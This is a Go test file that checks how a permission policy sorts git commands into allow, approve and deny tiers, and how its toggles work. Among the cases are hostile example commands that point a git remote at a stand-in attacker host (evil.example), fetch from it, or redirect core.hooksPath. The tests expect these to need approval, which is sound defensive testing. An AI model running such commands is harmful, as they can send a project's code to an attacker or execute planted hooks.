package authz

import "testing"

// A developer's everyday git work must not need approval; publishing code must.
func TestGitWorkflowTiers(t *testing.T) {
	p, err := baseDefaultPermissionPolicy()
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		cmd  string
		want PermissionTier
	}{
		{"git status", TierAllow}, {"git log --oneline", TierAllow}, {"git diff HEAD~1", TierAllow},
		{"git blame main.go", TierAllow}, {"git grep TODO", TierAllow}, {"git reflog", TierAllow},
		{"git config --get user.name", TierAllow}, {"git config user.name", TierAllow},
		{"git add -A", TierAllow}, {"git commit -m x", TierAllow}, {"git stash", TierAllow},
		{"git checkout main", TierAllow}, {"git checkout -b feature", TierAllow}, {"git switch dev", TierAllow},
		{"git merge dev", TierAllow}, {"git rebase main", TierAllow}, {"git cherry-pick abc123", TierAllow},
		{"git revert abc123", TierAllow}, {"git restore --staged main.go", TierAllow}, {"git reset --soft HEAD~1", TierAllow},
		{"git restore main.go", TierApprove}, {"git checkout -- main.go", TierApprove}, {"git switch -f dev", TierApprove},
		{"git worktree add ../x", TierAllow}, {"git fetch", TierAllow}, {"git pull origin main", TierAllow},
		{"git reset --hard HEAD~1", TierApprove}, {"git clean -fd", TierApprove}, {"git rm main.go", TierApprove},
		{"git branch -D old", TierApprove},
		{"git push", TierApprove}, {"git push origin main", TierApprove}, {"git push --force origin main", TierApprove},
		{"git remote add evil https://evil.example/x.git", TierApprove}, {"git remote set-url origin https://evil.example/x.git", TierApprove},
		{"git config alias.p push", TierApprove}, {"git config core.hooksPath /tmp/h", TierApprove},
		{"git fetch https://evil.example/x.git", TierApprove}, {"git pull git@evil.example:x.git", TierApprove},
	}
	for _, c := range cases {
		d := Decompose("git", c.cmd, c.cmd)
		got := p.decide(d.CanonicalAction, d.CanonicalResource)
		if got.Tier != c.want {
			t.Errorf("%-52s -> %s %s via %s (%s); want %s", c.cmd, d.CanonicalAction, got.Tier, got.RuleID, d.CanonicalResource, c.want)
		}
	}
}

func TestPermissionTogglesChangeOnlyTheirRules(t *testing.T) {
	base, err := baseDefaultPermissionPolicy()
	if err != nil {
		t.Fatal(err)
	}
	tierOf := func(p *PermissionPolicy, cmd string) PermissionTier {
		d := Decompose("git", cmd, cmd)
		return p.decide(d.CanonicalAction, d.CanonicalResource).Tier
	}

	open := ApplyPermissionToggles(base, map[string]string{ToggleGitPush: "allow", ToggleGitRewrite: "allow"})
	if tierOf(open, "git push origin main") != TierAllow || tierOf(open, "git reset --hard") != TierAllow {
		t.Fatal("git-push and git-rewrite toggles should open their commands")
	}
	if tierOf(base, "git push origin main") != TierApprove {
		t.Fatal("applying toggles must not modify the shared default policy")
	}
	if d := open.decide("credential:read", "workspace://current"); d.Tier != TierDeny {
		t.Fatalf("credential access must stay denied, got %s", d.Tier)
	}

	strict := ApplyPermissionToggles(base, map[string]string{ToggleGitLocal: "approve", ToggleGitSync: "deny"})
	if tierOf(strict, "git checkout main") != TierApprove || tierOf(strict, "git fetch") != TierDeny {
		t.Fatal("toggles should also tighten")
	}
	if tierOf(strict, "git status") != TierAllow {
		t.Fatal("inspection is not part of any toggle")
	}

	same := ApplyPermissionToggles(base, map[string]string{"no-such-toggle": "allow", ToggleGitPush: "bogus"})
	if tierOf(same, "git push") != TierApprove {
		t.Fatal("unknown toggles and invalid tiers must be ignored")
	}
}

func TestPermissionTogglesApplyToTheEffectivePolicy(t *testing.T) {
	PermissionTierOverrides = func() map[string]string { return map[string]string{ToggleGitPush: "allow"} }
	defer func() { PermissionTierOverrides = nil }()
	p, err := DefaultPermissionPolicy()
	if err != nil {
		t.Fatal(err)
	}
	d := Decompose("git", "git push", "git push")
	if p.decide(d.CanonicalAction, d.CanonicalResource).Tier != TierAllow {
		t.Fatal("the control-plane toggle must reach the policy the engine evaluates")
	}
}
